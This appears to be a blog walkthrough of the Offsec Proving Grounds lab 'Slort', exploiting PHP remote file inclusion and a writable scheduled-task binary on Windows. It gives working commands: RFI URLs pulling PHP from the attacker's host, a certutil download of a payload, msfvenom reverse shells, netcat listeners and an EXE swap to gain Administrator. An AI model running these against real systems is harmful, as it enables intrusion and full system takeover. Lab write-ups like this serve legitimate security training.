---
layout: post
title: "Offsec Proving Grounds - Slort Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-28
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows, rfi]
img: ":2025-12-28-slort/Pasted-image-20251228122648.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Slort — Proving Grounds

**IP:** 192.168.227.53
**OS:** Windows 10 Pro (10.0.19042 x64)
**Stack:** Apache 2.4.43 / XAMPP / PHP 7.4.6
**Vulnerability chain:** RFI in `page=` parameter → low-priv shell → writable scheduled task EXE swap → Administrator

---

## 1. Overview

Slort runs a XAMPP stack on Windows 10 with a PHP site that passes a `page=` parameter directly to `include()` — a textbook remote file inclusion vulnerability. Getting the initial shell is straightforward once you spot the parameter. The escalation path is a scheduled task running a writable executable in `C:\Backup\` every five minutes — you swap the EXE for a reverse shell payload and wait. Two flags, two separate shells, clean chain.

---

## 2. Reconnaissance

### 2.1 Port Scan

```bash
rustscan -a 192.168.227.53 --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | FileZilla ftpd 0.9.41 beta |
| 135/139/445 | SMB/RPC | Windows |
| 3306 | MySQL | MariaDB (remote connections blocked) |
| 4443 | HTTP | Apache 2.4.43 / XAMPP / PHP 7.4.6 |
| 8080 | HTTP | Apache 2.4.43 / XAMPP / PHP 7.4.6 |

Two Apache instances — port 4443 and 8080 — both running the same XAMPP stack. The document root is `C:/xampp/htdocs` and the server name is `slort`. The MariaDB on 3306 rejects remote connections so it's a dead end without a foothold first.

### 2.2 Web Enumeration

Browsing port 8080 lands on the default XAMPP dashboard at `/dashboard/`. I ran directory brute force and found a `/site/` directory:

```bash
feroxbuster -u http://192.168.227.53:8080 -C 403 404 405 503 -x php,txt -t 5 -r -q
```

Navigating to `/site/` redirected to `/site/index.php?page=main.php`. The `page=` parameter loading a PHP file is an immediate flag for file inclusion testing.

![:img](:2025-12-28-slort/Pasted-image-20251228123009.png)

---

## 3. Vulnerability Identification

I tested the `page=` parameter with a garbage value to check how the application handles it:

```bash
curl "http://192.168.227.53:8080/site/index.php?page=hola"
```

The response leaked the full server path and confirmed a bare `include()` call:

```
Warning: include(hola): failed to open stream: No such file or directory in
C:\xampp\htdocs\site\index.php on line 4
```

The application is passing the `page` value directly to PHP's `include()` with no sanitisation. I then pointed the parameter at my Kali machine to confirm outbound requests were reaching me — a connection arrived on my listener, confirming **Remote File Inclusion**.

For privilege escalation: once on the box I found `C:\Backup\` is fully writable by the `Users` group (`BUILTIN\Users:(OI)(CI)(F)`), and `C:\Backup\info.txt` reveals a scheduled task running `TFTP.EXE` from that same directory every five minutes. The scheduled task runs as Administrator.

---

## 4. Exploitation

### Step 1 — Confirm RFI and code execution

I started a Python HTTP server and confirmed the target fetched my hosted file:

```bash
sudo python3 -m http.server 80
```

```bash
curl "http://192.168.227.53:8080/site/index.php?page=http://192.168.45.245/info.php"
```

The phpinfo output rendered in the response — arbitrary PHP code is executing on the target.

![:img](:2025-12-28-slort/Pasted-image-20251228124013.png)

### Step 2 — Generate a reverse shell payload

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.45.245 LPORT=445 -f exe > shell.exe
```

**Why it works:** PHP's `include()` will fetch a remote URL and execute it as PHP code if `allow_url_include` is on — a XAMPP misconfiguration that's on by default in older versions. Because the PHP process is running under the XAMPP service account, we get a shell as that user.

### Step 3 — Deliver and trigger the shell via RFI

I created `pwn.php` to download the payload via `certutil`:

```php
<?php
$exec = system('certutil.exe -urlcache -split -f "http://192.168.45.245/shell.exe" shell.exe', $val);
?>
```

Triggered the download:

```bash
curl "http://192.168.227.53:8080/site/index.php?page=http://192.168.45.245/pwn.php"
```

Then updated `pwn.php` to execute the payload:

```php
<?php
$exec = system('shell.exe', $val);
?>
```

Set up a listener and triggered it:

```bash
nc -nlvp 445
curl "http://192.168.227.53:8080/site/index.php?page=http://192.168.45.245/pwn.php"
```

Shell landed in `C:\xampp\htdocs\site>`.

![:img](:2025-12-28-slort/Pasted-image-20251228124532.png)

---

## 5. Post-Exploitation

With the initial shell I grabbed the local flag from the current user's desktop, then enumerated the filesystem for escalation paths.

**local.txt:** `687ea352185068c10fecf7394d4e4efb`

Checking `C:\`:

```
C:\>dir
06/12/2020  07:45 AM    <DIR>    Backup
```

The `C:\Backup\` directory stood out immediately — it's not a standard Windows directory. I checked permissions:

```
C:\>icacls Backup
Backup BUILTIN\Users:(OI)(CI)(F)
```

Full access for `Users`. Inside the directory:

```
C:\Backup>type info.txt
Run every 5 minutes:
C:\Backup\TFTP.EXE -i 192.168.234.57 get backup.txt
```

A scheduled task running `TFTP.EXE` every five minutes, from a directory we have full write access to. The path to Administrator is clear.

![:img](:2025-12-28-slort/Pasted-image-20251228130239.png)

---

## 6. Privilege Escalation

### Step 1 — Generate a second payload

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.45.245 LPORT=3306 -f exe > evil.exe
```

I used port 3306 to blend in — it was already open on the target.

### Step 2 — Swap TFTP.EXE

From the low-priv shell, I downloaded the payload and swapped the binary:

```cmd
certutil.exe -urlcache -split -f "http://192.168.45.245/evil.exe" "C:\Backup\evil.exe"
move TFTP.EXE TFTP.EXE_BKP
move evil.exe TFTP.EXE
```

**Why it works:** The scheduled task runs `C:\Backup\TFTP.EXE` by absolute path as Administrator. Because `Users` have `(OI)(CI)(F)` — full control including write — we can replace the binary. When the task fires it executes our payload with Administrator privileges.

### Step 3 — Catch the Administrator shell

```bash
nc -nlvp 3306
```

After up to five minutes the task fired and the shell connected back:

```
connect to [192.168.45.245] from (UNKNOWN) [192.168.227.53]
Microsoft Windows [Version 10.0.19042.xxxxxx]

C:\Windows\system32>whoami
slort\administrator
```

![:img](:2025-12-28-slort/Pasted-image-20251228143854.png)

---

## 7. Proof

```cmd
hostname; whoami; type C:\Users\Administrator\Desktop\proof.txt; ipconfig
```

```
SLORT
slort\administrator
8f668f9653dd9a9f2fccbb4eaa38591c
```

![:img](:2025-12-28-slort/Pasted-image-20251228144216.png)

---

## 8. What I Learned

**What worked:**
- Testing `page=` with a garbage value immediately revealed the bare `include()` call and the full server path — error messages are gold for identifying file inclusion
- The two-step RFI approach (download first via certutil, then execute) is reliable on Windows targets where the PHP process doesn't have a direct shell spawn path

**What I got stuck on:**
- The `C:\Backup\` directory only stands out if you're actively enumerating non-standard directories on `C:\` — it's easy to skip if you go straight to `C:\Users\` and `Program Files`. Worth making a habit of listing `C:\` root before anything else.

**Key takeaway:**
Scheduled tasks are a classic Windows privesc path, but the key detail here is checking who owns the directory the binary lives in — not just whether the binary itself is writable. `icacls` on the *parent directory* can reveal inherited permissions that make the EXE swappable even if the EXE itself has tighter ACLs. Always check the directory, not just the file.

---

## 9. References

- XAMPP `allow_url_include` misconfiguration — PHP remote file inclusion via `include()`
- Windows scheduled task binary hijacking via writable directory (`icacls`)
- `certutil.exe` as a LOLBin for file download on Windows targets
